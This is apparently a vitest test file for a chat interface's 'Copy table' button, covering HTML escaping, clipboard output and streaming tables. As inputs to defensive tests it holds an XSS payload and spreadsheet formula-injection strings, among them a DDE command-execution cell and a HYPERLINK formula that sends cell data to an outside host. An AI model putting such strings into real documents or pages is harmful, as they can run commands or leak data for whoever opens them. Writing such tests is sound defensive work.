import { act, createElement } from 'react';
import type { Root } from 'react-dom/client';
import { afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import type { TableCard } from '../src/interaction/card';
import { tableWords } from '../web/src/cards';
import { tableCopy } from '../web/src/tablecopy';
import { FakeEvent, type FakeNode, installFakeWindow } from './fake-dom';

/*
 * Copy table: what it writes (cells for a spreadsheet and tab-separated text, from the words the page draws), when a
 * table has the button, and what the button says.
 */

let win = installFakeWindow();
let createRoot: typeof import('react-dom/client').createRoot;
let Markdown: typeof import('../web/src/markdown').Markdown;
let CardView: typeof import('../web/src/views/CardView').CardView;
const mounted: Root[] = [];

beforeAll(async () => {
  ({ createRoot } = await import('react-dom/client'));
  ({ Markdown } = await import('../web/src/markdown'));
  ({ CardView } = await import('../web/src/views/CardView'));
});

beforeEach(() => {
  win = installFakeWindow();
});

afterEach(async () => {
  for (const root of mounted.splice(0)) await act(async () => root.unmount());
  vi.useRealTimers();
  vi.unstubAllGlobals();
});

/** Mounts Markdown; `draw` draws it again with other props, as a streaming answer is. */
async function markdown(props: Parameters<typeof Markdown>[0]) {
  const node = win.document.createElement('div');
  win.document.body.appendChild(node);
  const root = createRoot(node as unknown as Element);
  mounted.push(root);
  const draw = (next: typeof props) => act(async () => root.render(createElement(Markdown, next)));
  await draw(props);
  return { node, draw };
}

const copyButton = (node: FakeNode) => node.querySelector('.copy-table');
const press = (button: FakeNode | null) => act(async () => void button?.dispatchEvent(new FakeEvent('click')));

/** A clipboard that takes ClipboardItems, as every browser quail runs in has; `written` is what each write held. */
function clipboard(write?: () => Promise<void>) {
  const written: Record<string, string>[] = [];
  vi.stubGlobal(
    'ClipboardItem',
    class {
      constructor(readonly parts: Record<string, Blob>) {}
    },
  );
  const take = async ([item]: { parts: Record<string, Blob> }[]) => {
    const texts = Object.entries(item.parts).map(async ([type, blob]) => {
      expect(blob.type).toBe(type);
      return [type, await blob.text()];
    });
    written.push(Object.fromEntries(await Promise.all(texts)));
  };
  vi.stubGlobal('navigator', { clipboard: { write: write ?? take } });
  return written;
}

/** What Copy table writes for `text`, the only table in it. */
async function copied(text: string) {
  const written = clipboard();
  const { node } = await markdown({ text });
  await press(copyButton(node));
  expect(written).toHaveLength(1);
  return written[0];
}

describe('tableCopy', () => {
  it('writes the cells as an HTML table and as tab-separated lines', () => {
    expect(
      tableCopy({
        head: ['Case', 'After'],
        rows: [
          ['Leap day', 'Mar 1'],
          ['', '7'],
        ],
      }),
    ).toEqual({
      html:
        '<table><thead><tr><th>Case</th><th>After</th></tr></thead>' +
        '<tbody><tr><td>Leap day</td><td>Mar 1</td></tr><tr><td></td><td>7</td></tr></tbody></table>',
      text: 'Case\tAfter\nLeap day\tMar 1\n\t7',
    });
  });

  it('writes no body for a table that has only a head', () => {
    expect(tableCopy({ head: ['A'], rows: [] })).toEqual({
      html: '<table><thead><tr><th>A</th></tr></thead></table>',
      text: 'A',
    });
  });

  it('escapes every cell, in the head as in the body', () => {
    const evil = `<img src=x onerror="alert('1')">&amp;`;
    const { html, text } = tableCopy({ head: [evil], rows: [[evil], ['</td></table><script>']] });
    expect(html.match(/<[^>]*>/g)?.join('')).toBe(
      '<table><thead><tr><th></th></tr></thead><tbody><tr><td></td></tr><tr><td></td></tr></tbody></table>',
    );
    expect(html).toContain('&lt;img src=x onerror=&quot;alert(&#39;1&#39;)&quot;&gt;&amp;amp;');
    expect(text.split('\n')[1]).toBe(evil);
  });

  it('makes a tab or a line break in a cell one space, so it never starts another cell or row', () => {
    for (const between of ['\t', '\n', '\r\n', '\v', '\f', '\u0085', '\u2028', '\u2029', ' \n ', '\n\n']) {
      const { html, text } = tableCopy({ head: ['H'], rows: [[`${between}a${between}b${between}`, 'c']] });
      expect(text, JSON.stringify(between)).toBe('H\na b\tc');
      expect(html, JSON.stringify(between)).toContain('<td>a b</td><td>c</td>');
    }
    // The space that keeps a number's groups together is the number's own.
    expect(tableCopy({ head: ['H'], rows: [['10\u202f000']] }).text).toBe('H\n10\u202f000');
  });

  it('puts an apostrophe before a cell that a spreadsheet would run, and before no other', () => {
    const runs = [
      '=HYPERLINK("https://example.com/?"&A1,"Open")',
      '=1+1',
      ' =1+1',
      '\n=1+1',
      '+SUM(A1:A9)',
      '-SUM(A1:A9)',
      "-2+3+cmd|' /C calc'!A0",
      '@SUM(A1:A9)',
      '+LOG10(A1)',
    ];
    for (const cell of runs) {
      const { html, text } = tableCopy({ head: [cell], rows: [['a', cell]] });
      expect(text).toBe(`'${cell.trim()}\na\t'${cell.trim()}`);
      expect(html.match(/<t[hd]>&#39;[=+@-]/g), cell).toHaveLength(2);
    }
    for (const cell of [
      '-5',
      '+3 %',
      '- item',
      '-',
      '@name',
      'a = b(c)',
      '(-5)',
      'f(x) | g',
      '+1 (555) 010-0000',
      '-5 (est.)',
    ])
      expect(tableCopy({ head: ['H'], rows: [[cell]] }), cell).toEqual({
        html: `<table><thead><tr><th>H</th></tr></thead><tbody><tr><td>${cell}</td></tr></tbody></table>`,
        text: `H\n${cell}`,
      });
  });
});

describe("Copy table under an answer's table", () => {
  it('writes both kinds, with the words of code, links and emphasis as they are drawn', async () => {
    const got = await copied(
      '| `case` | **Link** |\n|---|---|\n| `a \\| b` | [the *docs*](https://example.com/x) |\n| R&amp;D &lt;b&gt; | ~~old~~ new |',
    );
    expect(got['text/plain']).toBe('case\tLink\na | b\tthe docs\nR&D <b>\told new');
    expect(got['text/html']).toContain('<td>R&amp;D &lt;b&gt;</td><td>old new</td>');
    expect(got['text/html']).not.toContain('href');
  });

  it('keeps a break the model wrote, or a tab it named, inside its cell', async () => {
    const got = await copied('| A | B |\n|---|---|\n| one<br>two | x&#9;y&#10;z |');
    expect(got['text/plain']).toBe('A\tB\none two\tx y z');
  });

  it('writes math as the terminal does', async () => {
    const got = await copied('| Size | Rate |\n|---|---|\n| $x^2 \\leq 10$ | $\\frac{a+b}{2}$ s |');
    expect(got['text/plain']).toBe('Size\tRate\nx² ≤ 10\t(a+b)/2 s');
  });

  it('writes a citation as it reads', async () => {
    const written = clipboard();
    const sources = [{ url: 'https://example.com/a', title: 'A' }];
    const { node } = await markdown({ text: '| A |\n|---|\n| Small [1] |', sources });
    await press(copyButton(node));
    expect(written[0]['text/plain']).toBe('A\nSmall [1]');
  });

  it('copies the table it stands under', async () => {
    const written = clipboard();
    const { node } = await markdown({ text: '| A |\n|---|\n| 1 |\n\nThen\n\n| B |\n|---|\n| 2 |' });
    const buttons = node.querySelectorAll('.copy-table');
    expect(buttons).toHaveLength(2);
    await press(buttons[1]);
    expect(written.map((w) => w['text/plain'])).toEqual(['B\n2']);
  });

  it('writes the text alone where the clipboard takes no items', async () => {
    const writeText = vi.fn(async () => {});
    vi.stubGlobal('ClipboardItem', undefined);
    vi.stubGlobal('navigator', { clipboard: { writeText } });
    const { node } = await markdown({ text: '| A | B |\n|---|---|\n| 1 | 2 |' });
    await press(copyButton(node));
    expect(writeText).toHaveBeenCalledExactlyOnceWith('A\tB\n1\t2');
    expect(copyButton(node)?.getAttribute('aria-label')).toBe('Copied');
  });

  it('says "Copied" for a moment, in its name and in the words it draws', async () => {
    clipboard();
    const { node } = await markdown({ text: '| A |\n|---|\n| 1 |' });
    const says = () => [
      copyButton(node)?.getAttribute('aria-label'),
      copyButton(node)?.querySelector('.drawn-words')?.getAttribute('data-words'),
    ];
    expect(says()).toEqual(['Copy table', 'Copy table']);
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
    await press(copyButton(node));
    await vi.waitFor(() => expect(says()).toEqual(['Copied', 'Copied']));
    await act(async () => vi.advanceTimersByTime(1500));
    expect(says()).toEqual(['Copy table', 'Copy table']);
  });

  it('does not say "Copied" when the clipboard refuses, or when there is none', async () => {
    clipboard(() => Promise.reject(new Error('NotAllowedError')));
    const { node } = await markdown({ text: '| A |\n|---|\n| 1 |' });
    await press(copyButton(node));
    expect(copyButton(node)?.getAttribute('aria-label')).toBe('Copy table');
    vi.stubGlobal('navigator', {});
    await press(copyButton(node));
    expect(copyButton(node)?.getAttribute('aria-label')).toBe('Copy table');
  });
});

describe('a table that is streaming in', () => {
  const TABLE = '| A | B |\n|---|---|\n| 1 | 2 |';

  it('has no button until something follows it or the answer ends', async () => {
    const { node, draw } = await markdown({ text: TABLE, cuts: [] });
    expect(node.querySelector('table')).not.toBeNull();
    expect(copyButton(node)).toBeNull();
    // A blank line could still be the start of nothing, and a row can still come.
    await draw({ text: `${TABLE}\n`, cuts: [] });
    expect(copyButton(node)).toBeNull();
    await draw({ text: `${TABLE}\n\nSo`, cuts: [] });
    expect(copyButton(node)).not.toBeNull();
    await draw({ text: TABLE });
    expect(copyButton(node)).not.toBeNull();
  });

  it('has none at the end of a list or a quote either, while the tables before it have theirs', async () => {
    const item = `1. First\n\n   ${TABLE.replaceAll('\n', '\n   ')}`;
    const quote = `> ${TABLE.replaceAll('\n', '\n> ')}`;
    for (const inside of [item, quote]) {
      const { node, draw } = await markdown({ text: `${TABLE}\n\n${inside}`, cuts: [] });
      expect(node.querySelectorAll('table'), inside).toHaveLength(2);
      expect(node.querySelectorAll('.copy-table'), inside).toHaveLength(1);
      await draw({ text: `${TABLE}\n\n${inside}` });
      expect(node.querySelectorAll('.copy-table'), inside).toHaveLength(2);
    }
  });

  it('adds no text of the button to what the cuts of the answer are measured on', async () => {
    clipboard();
    const { node } = await markdown({ text: `${TABLE}\n\nSo`, cuts: [] });
    expect(node.textContent).toBe('AB12So');
    await press(copyButton(node));
    expect(copyButton(node)?.getAttribute('aria-label')).toBe('Copied');
    expect(node.textContent).toBe('AB12So');
  });
});

describe('Copy table on a table card', () => {
  const card: TableCard = {
    kind: 'table',
    title: 'States',
    columns: [{ label: 'State' }, { label: 'Birds', numeric: true }],
    rows: [
      ['Texas', 9],
      ['Ohio', 1200],
      ['Iowa', null],
      ...Array.from({ length: 20 }, (_, i): [string, number] => [`County ${i}`, 0]),
    ],
  };

  it('has every row the card holds, folded away or not, in the order it is sorted, and nothing for a gap', () => {
    const { head, rows } = tableWords(card, undefined);
    expect(head).toEqual(['State', 'Birds']);
    expect(rows).toHaveLength(23);
    expect(rows.slice(0, 3)).toEqual([
      ['Texas', '9'],
      ['Ohio', '1,200'],
      ['Iowa', ''],
    ]);
    const sorted = tableWords(card, { column: 1, descending: true }).rows;
    expect([sorted[0], sorted.at(-1)]).toEqual([
      ['Ohio', '1,200'],
      ['Iowa', ''],
    ]);
  });

  it('copies them from its foot', async () => {
    const written = clipboard();
    const node = win.document.createElement('div');
    win.document.body.appendChild(node);
    const root = createRoot(node as unknown as Element);
    mounted.push(root);
    await act(async () => root.render(createElement(CardView, { card, slot: { place: 'answer' } } as never)));
    await press(node.querySelector('.tool-card-foot')?.querySelector('.copy-table') ?? null);
    expect(written[0]['text/plain'].split('\n').slice(0, 4)).toEqual([
      'State\tBirds',
      'Texas\t9',
      'Ohio\t1,200',
      'Iowa\t',
    ]);
    expect(written[0]['text/plain'].split('\n')).toHaveLength(24);
  });
});
